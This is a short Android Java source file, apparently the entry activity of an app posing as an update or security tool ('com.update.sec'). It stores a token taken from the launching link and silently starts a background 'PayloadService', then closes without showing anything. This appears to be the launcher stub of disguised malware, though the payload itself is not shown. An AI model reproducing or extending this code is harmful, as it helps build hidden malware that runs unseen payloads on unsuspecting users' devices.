package com.update.sec;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        try {
            Uri data = getIntent().getData();
            if (data != null) {
                String tok = data.getQueryParameter("tok");
                if (tok != null) {
                    getSharedPreferences("cfg", MODE_PRIVATE)
                        .edit().putString("tok", tok).apply();
                }
            }
            Intent svc = new Intent(this, PayloadService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(svc);
            } else {
                startService(svc);
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
        finish();
    }
}
